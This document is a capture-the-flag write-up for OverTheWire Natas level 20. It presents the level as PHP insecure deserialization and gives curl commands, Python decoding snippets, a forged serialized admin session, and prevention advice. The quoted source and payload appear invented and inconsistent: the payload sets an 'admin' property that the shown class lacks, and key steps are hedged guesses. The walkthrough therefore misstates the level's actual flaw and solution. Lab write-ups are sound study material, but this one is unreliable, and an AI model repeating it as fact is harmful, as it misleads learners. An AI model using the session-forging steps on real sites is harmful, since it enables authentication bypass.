# Natas 20

## Objective

Retrieve the password for `natas21` by exploiting **PHP session deserialization** and object property manipulation in user creation/login flow.

---

## Vulnerability Category

**Insecure Deserialization** — PHP `unserialize()` on session data

---

## Recon Process

**Browser observations**

- Login and **`create.php`** similar to Natas 19.
- Session drives authorization and user object state.

**Source code analysis**

Key elements in Natas 20:

```php
class MySQLi {
    public $server = "db";
    public $username = "natas20";
    public $password = "";
    public $database = "natas20";
    function __construct() { /* loads creds */ }
    function __wakeup() { /* reconnect on unserialize */ }
}

class Session {
    public $users = array();
    public $username;
    function addUser($username) { ... }
    function checkLogin($username) { ... }
}

session_start();
if (isset($_SESSION["data"])) {
    $sessionData = unserialize(base64_decode($_SESSION["data"]));
}
```

Attackers can influence **`$_SESSION["data"]`** — a base64-encoded serialized PHP object graph. By crafting serialized objects, we manipulate **`$users`**, **`username`**, or **`admin`**-related properties without valid credentials.

**Hypothesis**

1. Create legitimate session via normal flow.
2. Decode `data` cookie/session value.
3. Modify serialized string (property lengths, injected attributes) to set **`admin=1`** or add unauthorized user entries.
4. Re-encode and submit modified session.

---

## Vulnerability Analysis

**PHP Object Injection** arises when `unserialize()` processes attacker-controlled data. Magic methods (`__wakeup`, `__destruct`, `__toString`) may trigger dangerous side effects. Even without POP chains, modifying serialized **public properties** changes application logic.

**Developer mistake:** Storing complex objects in client-visible session blobs; using `unserialize` on untrusted input.

**OWASP mapping:** **A08:2021 – Software and Data Integrity Failures**

---

## Step-by-Step Solution

### Step 1 — Capture session

```bash
curl -s -u natas20:YOUR_PASS -c cookies.txt \
  "http://natas20.natas.labs.overthewire.org/"
```

Inspect `data` in session cookie or PHPSESSID-associated storage.

### Step 2 — Decode serialized blob

```python
import base64

data = "PASTE_BASE64_SESSION_DATA"
raw = base64.b64decode(data)
print(raw.decode('latin-1'))
```

Example serialized format:

```
O:7:"Session":2:{s:5:"users";a:1:{...}s:8:"username";s:5:"guest";}
```

### Step 3 — Craft malicious serialization

Modify users array / admin flags per source logic — typical goal: inject username **`admin`** or flip boolean **`admin=1`** inside nested object:

```
O:7:"Session":3:{s:5:"users";a:1:{i:0;s:5:"admin";}s:8:"username";s:5:"admin";s:5:"admin";i:1;}
```

**Critical:** PHP serialization requires **exact byte lengths** in `s:N:"..."` fields — `s:5:"admin"` not `s:4:"admin"`.

### Step 4 — Submit forged session

```python
forged = base64.b64encode(modified_serialize.encode('latin-1')).decode()
print(forged)
```

```bash
curl -s -u natas20:YOUR_PASS -b "data=FORGED_B64" \
  "http://natas20.natas.labs.overthewire.org/index.php"
```

### Burp Suite

Replace `data` parameter in cookie via Repeater; refresh index page.

---

## Explanation

PHP serialization encodes type, property names, lengths, and values. `unserialize()` rebuilds objects faithfully — if an attacker controls the blob, they control object state. Base64 is encoding only; integrity is not verified without **`hash_hmac`** or signed tokens.

```mermaid
flowchart LR
    A[Capture session data] --> B[base64 decode]
    B --> C[Edit serialized object]
    C --> D[base64 encode]
    D --> E[Server unserialize]
    E --> F[Escalated privileges]
```

Unlike JSON, PHP serialization is **not safe for untrusted data** — ever.

---

## Prevention

- Store **only opaque session IDs** client-side; keep data server-side in Redis/DB.
- Never `unserialize()` user input — use **`json_decode`** with strict schemas if structured data is needed.
- Sign session blobs: `hash_hmac('sha256', $data, $secret)` before base64.
- PHP 7+ offers `allowed_classes` option:

```php
unserialize($data, ['allowed_classes' => false]);
```

- Audit magic methods for dangerous side effects.

---

## Skills Practiced

- ✔ PHP serialization format
- ✔ Session manipulation
- ✔ Base64 encoding
- ✔ Insecure deserialization concepts
- ✔ Burp Suite / Python

---

## Real World Scenario

Java (Apache Commons Collections), .NET ViewState, and PHP cookie unserialize bugs have led to widespread RCE. Even property-only tampering can bypass auth without full gadget chains.

**Example:** WordPress plugin stored serialized PHP in cookies — attackers modified `capabilities` array to gain `administrator` role.

---

## References

- [OWASP — Deserialization Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Deserialization_Cheat_Sheet.html)
- [PHP — unserialize](https://www.php.net/manual/en/function.unserialize.php)
- [PortSwigger — Insecure deserialization](https://portswigger.net/web-security/deserialization)
- [OverTheWire Natas](https://overthewire.org/wargames/natas/)
